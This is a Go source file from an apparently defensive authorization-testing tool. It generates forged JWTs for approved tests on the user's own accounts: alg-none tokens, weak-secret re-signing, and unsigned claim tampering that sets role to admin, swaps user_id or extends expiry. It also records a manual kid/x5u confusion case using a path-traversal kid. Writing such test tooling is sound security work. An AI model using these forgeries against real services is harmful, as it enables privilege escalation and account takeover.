package authz

// jwt.go — JWT manipulation (DESIGN.md §4.3).
//
// ALL JWT tests require --approve: they forge credentials.
// The driver prints JWTWarning before firing any of them.
// The weak-secret list is a small built-in list only
// (secret, password, changeme, app name) — NOT a brute-force
// wordlist, and no JWT brute-force secret cracking is built.
// kid/x5u confusion is NOT auto-fired: BuildKidX5UManualCase
// records it as a lab-only manual test case the user runs by
// hand (DESIGN §4.3). Each JWT test is a one-field mutation
// of the Authorization header.

import (
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"strings"
	"time"
)

// JWTWarning is printed before any JWT forgery test runs.
const JWTWarning = "WARNING: JWT forgery is credential forgery against your own test accounts — these tests run only with --approve, only against your own accounts, and a server that accepts a forged token is a candidate, not a finding."

// WeakSecrets is the small built-in weak-secret list (DESIGN
// §4.6 / Q-R2-5). The app name is appended by the caller.
var WeakSecrets = []string{"secret", "password", "changeme"}

// JWTCase is one JWT manipulation test: a one-field mutation
// of the Authorization header.
type JWTCase struct {
	Kind        string `json:"kind"` // alg-none | weak-secret | claim-role | claim-user | claim-expiry
	Description string `json:"description"`
	Token       string `json:"-"` // live value: never written to evidence files
}

// ManualTestCase is a test the tool records but never fires.
type ManualTestCase struct {
	Kind        string `json:"kind"`
	Description string `json:"description"`
	Steps       string `json:"steps"`
}

// IsJWT reports whether s looks like a JWT (three
// dot-separated base64url segments).
func IsJWT(s string) bool {
	parts := strings.Split(s, ".")
	if len(parts) != 3 {
		return false
	}
	for _, p := range parts {
		if p == "" {
			return false
		}
		if _, err := base64.RawURLEncoding.DecodeString(p); err != nil {
			return false
		}
	}
	return true
}

// BearerToken extracts the token from an Authorization header
// value ("Bearer <token>"), or "" when it is not a bearer token.
func BearerToken(authHeader string) string {
	if strings.HasPrefix(strings.ToLower(authHeader), "bearer ") {
		return strings.TrimSpace(authHeader[len("Bearer "):])
	}
	return ""
}

func b64JSON(v any) (string, error) {
	data, err := json.Marshal(v)
	if err != nil {
		return "", err
	}
	return base64.RawURLEncoding.EncodeToString(data), nil
}

func signHS256(unsigned, secret string) string {
	mac := hmac.New(sha256.New, []byte(secret))
	mac.Write([]byte(unsigned))
	return base64.RawURLEncoding.EncodeToString(mac.Sum(nil))
}

// AlgNone strips the signature and sets alg: none
// (header.payload. with an empty signature).
func AlgNone(token string) (string, error) {
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return "", fmt.Errorf("jwt alg-none: not a JWT (want 3 segments)")
	}
	var header map[string]any
	raw, err := base64.RawURLEncoding.DecodeString(parts[0])
	if err != nil {
		return "", fmt.Errorf("jwt alg-none: decode header: %w", err)
	}
	if err := json.Unmarshal(raw, &header); err != nil {
		return "", fmt.Errorf("jwt alg-none: parse header: %w", err)
	}
	header["alg"] = "none"
	delete(header, "kid")
	delete(header, "x5u")
	h, err := b64JSON(header)
	if err != nil {
		return "", err
	}
	return h + "." + parts[1] + ".", nil
}

// TamperClaim returns a copy of the token with one claim set
// to value, re-signed with the empty signature removed — i.e.
// the token is unsigned after tampering (the signature is
// dropped, not forged): a server that accepts it is trusting
// an unsigned token. The original signature is NOT reused:
// reusing it would present a token whose signature does not
// match its payload, which every verifier rejects for the
// wrong reason (signature mismatch rather than claim trust).
// Callers that want a re-signed token use WeakSecretSign.
func TamperClaim(token, claim string, value any) (string, error) {
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return "", fmt.Errorf("jwt tamper: not a JWT (want 3 segments)")
	}
	var payload map[string]any
	raw, err := base64.RawURLEncoding.DecodeString(parts[1])
	if err != nil {
		return "", fmt.Errorf("jwt tamper: decode payload: %w", err)
	}
	if err := json.Unmarshal(raw, &payload); err != nil {
		return "", fmt.Errorf("jwt tamper: parse payload: %w", err)
	}
	payload[claim] = value
	p, err := b64JSON(payload)
	if err != nil {
		return "", err
	}
	return parts[0] + "." + p + ".", nil
}

// WeakSecretSign re-signs the token's header.payload with one
// weak secret (HMAC-SHA256). It does not change any claim.
func WeakSecretSign(token, secret string) (string, error) {
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return "", fmt.Errorf("jwt weak-secret: not a JWT (want 3 segments)")
	}
	unsigned := parts[0] + "." + parts[1]
	return unsigned + "." + signHS256(unsigned, secret), nil
}

// BuildJWTCases builds every auto-fired JWT test for one
// bearer token: alg-none, one weak-secret forgery per secret,
// role -> admin, user_id swap, expiry extension. The app name
// is appended to the weak-secret list (DESIGN §4.3). The
// caller must hold --approve before firing any of these.
// userID is the peer account's user id for the swap case;
// when "" the swap case is omitted.
func BuildJWTCases(token, appName, userID string) ([]JWTCase, error) {
	if !IsJWT(token) {
		return nil, fmt.Errorf("jwt: not a JWT (want 3 base64url segments)")
	}
	var cases []JWTCase
	if t, err := AlgNone(token); err == nil {
		cases = append(cases, JWTCase{Kind: "alg-none",
			Description: "strip signature, alg: none", Token: t})
	}
	secrets := append(append([]string{}, WeakSecrets...), appName)
	seen := map[string]bool{}
	for _, s := range secrets {
		if s == "" || seen[s] {
			continue
		}
		seen[s] = true
		if t, err := WeakSecretSign(token, s); err == nil {
			cases = append(cases, JWTCase{Kind: "weak-secret",
				Description: "re-sign with weak secret " + s, Token: t})
		}
	}
	if t, err := TamperClaim(token, "role", "admin"); err == nil {
		cases = append(cases, JWTCase{Kind: "claim-role",
			Description: "role claim -> admin (unsigned)", Token: t})
	}
	if userID != "" {
		if t, err := TamperClaim(token, "user_id", userID); err == nil {
			cases = append(cases, JWTCase{Kind: "claim-user",
				Description: "user_id claim -> peer account (unsigned)", Token: t})
		}
	}
	future := time.Now().Add(365 * 24 * time.Hour).Unix()
	if t, err := TamperClaim(token, "exp", future); err == nil {
		cases = append(cases, JWTCase{Kind: "claim-expiry",
			Description: "expiry extended +1y (unsigned)", Token: t})
	}
	return cases, nil
}

// BuildKidX5UManualCase records the kid/x5u confusion test
// as a LAB-ONLY manual case. It is never auto-fired: a
// directory-traversal kid fires only against the user's own
// test accounts in a lab, by hand (DESIGN §4.3).
func BuildKidX5UManualCase() ManualTestCase {
	return ManualTestCase{
		Kind:        "kid/x5u-confusion",
		Description: "kid/x5u confusion is recorded, never auto-fired",
		Steps:       "Lab-only, by hand, own test accounts: set kid to a traversal value (e.g. ../../dev/null or a file URL) or x5u to an attacker-controlled URL serving a crafted key, and observe whether the server verifies the signature against the attacker-supplied key. On production this is recorded as a manual test case, not fired by the tool.",
	}
}
